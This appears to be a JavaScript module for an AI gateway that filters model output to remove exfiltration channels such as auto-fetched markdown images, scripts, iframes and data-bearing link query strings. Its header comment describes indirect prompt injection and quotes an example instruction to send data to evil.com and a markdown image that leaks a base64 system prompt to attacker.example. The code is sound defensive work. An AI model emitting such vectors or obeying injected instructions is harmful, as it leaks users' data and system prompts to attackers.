/**
 * Output-side egress channel control.
 *
 * The problem this solves
 * ----------------------
 * Detecting the *instruction* to exfiltrate ("send the summary to evil.com")
 * is only half of the indirect-injection kill chain. The other half is the
 * model actually emitting the exfiltration vector, and the canonical one needs
 * no user interaction at all:
 *
 *     ![](https://attacker.example/pixel.png?d=<base64 of the system prompt>)
 *
 * Any client that renders that markdown fetches the URL immediately, and the
 * data leaves in the query string. The user sees a broken image at worst. The
 * same holds for <img>, <iframe>, <script>, CSS url() and svg handlers if the
 * application renders model output as HTML.
 *
 * Policy, and why it is split
 * ---------------------------
 * Auto-fetched content and clickable links are NOT the same risk and must not
 * get the same treatment:
 *
 *   - Auto-fetched (image, iframe, script, embed, css url, event handler):
 *     fires without consent, so it is neutralised unless its host is
 *     explicitly allowlisted. There is no legitimate reason for a text
 *     completion gateway to emit one.
 *   - Clickable links: require a deliberate click, and a grounded answer
 *     legitimately cites sources. These are kept, but a data-bearing query
 *     string is stripped, since that is the part that carries the payload.
 *
 * Defanging rather than dropping keeps the answer readable: the user still
 * sees that something was removed and where it pointed.
 *
 * This does not make the application safe. If the app renders model output as
 * HTML it still needs its own sanitiser and a content security policy. What
 * this does is stop the gateway from being the thing that hands over the
 * payload, which is the part the gateway can actually control.
 */

const config = require('../utils/config');
const logger = require('../utils/logger');

const log = logger.child ? logger.child({ module: 'egressFilter' }) : logger;

/** Schemes that execute or fetch rather than navigate. */
const DANGEROUS_SCHEME = /^(?:javascript|data|vbscript|file|blob):/i;

/**
 * HTML constructs that fetch or execute on render.
 * Matched on the entity-decoded view so &#106;avascript: cannot slip past.
 */
const ACTIVE_HTML = [
  { id: 'egress.html_script', re: /<\s*script\b[\s\S]*?(?:<\s*\/\s*script\s*>|$)/gi },
  { id: 'egress.html_iframe', re: /<\s*iframe\b[^>]*>(?:[\s\S]*?<\s*\/\s*iframe\s*>)?/gi },
  { id: 'egress.html_object', re: /<\s*(?:object|embed|applet)\b[^>]*>/gi },
  { id: 'egress.html_image', re: /<\s*img\b[^>]*>/gi },
  { id: 'egress.html_remote_style', re: /<\s*(?:link|style)\b[^>]*>/gi },
  { id: 'egress.html_meta_refresh', re: /<\s*meta\b[^>]*http-equiv\s*=\s*["']?refresh[^>]*>/gi },
  { id: 'egress.html_event_handler', re: /\bon[a-z]{3,20}\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)/gi },
  { id: 'egress.css_url', re: /url\s*\(\s*["']?\s*(?:https?:)?\/\/[^)]*\)/gi },
  { id: 'egress.svg_inline', re: /<\s*svg\b[\s\S]*?(?:<\s*\/\s*svg\s*>|$)/gi },
  // Plain <a href="https://..."> is a link and is left alone, matching the
  // markdown-link policy. Only an executing scheme is treated as active.
  {
    id: 'egress.html_dangerous_href',
    re: /<\s*a\b[^>]*>/gi,
    when: (decoded) =>
      /\bhref\s*=\s*["']?\s*(?:javascript|data|vbscript|file|blob)\s*:/i.test(decoded)
  }
];

/** A query or fragment long enough and dense enough to be carrying data. */
const DATA_BEARING = /[?#][^\s)]{24,}/;
const ENCODED_BLOB = /(?:[A-Za-z0-9+/]{40,}={0,2}|(?:%[0-9A-Fa-f]{2}){12,}|[0-9a-fA-F]{48,})/;

const MASK = {
  image: '[image removed by gateway: auto-fetch to %HOST%]',
  active: '[active content removed by gateway]',
  query: '[query removed by gateway]'
};

/**
 * Decode HTML entities and percent-encoding far enough to see the real scheme
 * and host. Only used for *detection*; the original text is what gets edited.
 */
function decodeForInspection(text) {
  let out = text.replace(/&#(x?)([0-9a-fA-F]+);?/g, (m, hex, code) => {
    const n = parseInt(code, hex ? 16 : 10);
    return Number.isFinite(n) && n > 0 && n < 0x110000 ? String.fromCodePoint(n) : m;
  });
  out = out
    .replace(/&amp;/gi, '&')
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"')
    .replace(/&#?39;/gi, "'");
  try {
    if (/%[0-9A-Fa-f]{2}/.test(out)) out = decodeURIComponent(out);
  } catch {
    /* malformed escapes are left as-is; the raw form is still scanned */
  }
  // Control and invisible characters are used to break up "java\0script:".
  return out.replace(/[\u0000-\u0008\u000B\u000C\u000E-\u001F\u200B-\u200F\u2060\uFEFF]/g, '');
}

function hostOf(url) {
  try {
    return new URL(url, 'https://local.invalid').hostname.toLowerCase();
  } catch {
    return null;
  }
}

function isAllowedHost(host, allowHosts) {
  if (!host || host === 'local.invalid') return true; // relative URL: no egress
  return allowHosts.some(
    (a) => host === a || (a.startsWith('.') ? host.endsWith(a) : host.endsWith(`.${a}`))
  );
}

/**
 * Scan and neutralise egress channels in model output.
 *
 * @param {string} text
 * @param {{allowHosts?: string[], requestId?: string|null}} opts
 * @returns {{text: string, findings: Array, modified: boolean, hosts: string[]}}
 */
function inspectEgress(text, opts = {}) {
  const { allowHosts = config.security.egressAllowedHosts || [], requestId = null } = opts;

  if (typeof text !== 'string' || !text) {
    return { text, findings: [], modified: false, hosts: [] };
  }

  let output = text;
  const findings = [];
  const hosts = new Set();
  const add = (id, detail) => findings.push({ id, category: 'egress', ...detail });

  // 1. Markdown images. Auto-fetched, so this is the highest-severity channel.
  output = output.replace(
    /!\[([^\]]*)\]\(\s*<?([^()\s>]+)>?(?:\s+["'][^"']*["'])?\s*\)/g,
    (match, alt, url) => {
      const probe = decodeForInspection(url);
      const host = hostOf(probe);
      if (DANGEROUS_SCHEME.test(probe.trim())) {
        add('egress.markdown_image_scheme', { scheme: probe.trim().split(':')[0] });
        return MASK.image.replace('%HOST%', 'non-http scheme');
      }
      if (!isAllowedHost(host, allowHosts)) {
        if (host) hosts.add(host);
        add('egress.markdown_image', {
          host,
          dataBearing: DATA_BEARING.test(probe) || ENCODED_BLOB.test(probe)
        });
        return MASK.image.replace('%HOST%', host || 'unknown host');
      }
      return match;
    }
  );

  // 2. Active HTML and CSS. Only relevant if the app renders output as HTML,
  //    which the gateway cannot know, so it is neutralised regardless.
  for (const { id, re, when } of ACTIVE_HTML) {
    const before = output;
    output = output.replace(new RegExp(re.source, re.flags), (m) => {
      // Each match is judged on its decoded form, so entity- and
      // percent-encoded payloads are caught, but the edit is applied to the
      // raw text so surrounding prose is never rewritten.
      const decoded = decodeForInspection(m);
      if (when && !when(decoded)) return m;
      const url = (decoded.match(
        /(?:src|href|data|content|url\s*\()\s*=?\s*["']?([^"'\s>)]+)/i
      ) || [])[1];
      const host = url ? hostOf(url) : null;
      if (host && host !== 'local.invalid') hosts.add(host);
      return MASK.active;
    });
    if (output !== before) add(id, {});
  }

  // 3a. Markdown targets using an executing scheme, image or link alike. The
  //     URL may itself contain parentheses, so one level of nesting is allowed.
  output = output.replace(
    /(!?)\[([^\]]*)\]\(\s*<?\s*([a-zA-Z][a-zA-Z0-9+.\-]*\s*:(?:[^()\s]|\([^)]*\))*)\s*>?\s*\)/g,
    (match, bang, label, url) => {
      const probe = decodeForInspection(url).replace(/\s+/g, '');
      if (!DANGEROUS_SCHEME.test(probe)) return match;
      add(bang ? 'egress.markdown_image_scheme' : 'egress.link_scheme', {
        scheme: probe.split(':')[0]
      });
      return bang ? MASK.image.replace('%HOST%', 'non-http scheme') : `${label} ${MASK.active}`;
    }
  );

  // 3b. Markdown links. Kept, because citing a source is legitimate, but a
  //    data-bearing query string is the payload and is removed.
  output = output.replace(
    /\[([^\]]*)\]\(\s*<?((?:https?:)?\/\/[^()\s>]+|[a-z][a-z0-9+.-]*:[^()\s>]+)>?\s*\)/gi,
    (match, label, url) => {
      const probe = decodeForInspection(url);
      if (DANGEROUS_SCHEME.test(probe.trim())) {
        add('egress.link_scheme', { scheme: probe.trim().split(':')[0] });
        return `${label} ${MASK.active}`;
      }
      if (DATA_BEARING.test(probe) && ENCODED_BLOB.test(probe)) {
        const host = hostOf(probe);
        if (host) hosts.add(host);
        add('egress.link_data_payload', { host });
        return `[${label}](${url.split(/[?#]/)[0]} ${MASK.query})`;
      }
      return match;
    }
  );

  // 4. Bare URLs carrying an encoded blob. Not auto-fetched, but it is the
  //    fallback channel once markdown is stripped, so it is worth recording.
  const bare = output.match(/\bhttps?:\/\/[^\s<>()"']{20,}/gi) || [];
  for (const u of bare) {
    const probe = decodeForInspection(u);
    if (DATA_BEARING.test(probe) && ENCODED_BLOB.test(probe)) {
      const host = hostOf(probe);
      if (host && !isAllowedHost(host, allowHosts)) {
        hosts.add(host);
        add('egress.bare_url_payload', { host });
        output = output.split(u).join(`${u.split(/[?#]/)[0]} ${MASK.query}`);
      }
    }
  }

  if (findings.length) {
    log.warn('Egress filter neutralised output content', {
      requestId,
      findings: findings.map((f) => f.id),
      hosts: [...hosts]
    });
  }

  return { text: output, findings, modified: output !== text, hosts: [...hosts] };
}

module.exports = { inspectEgress, decodeForInspection, hostOf, isAllowedHost, ACTIVE_HTML };
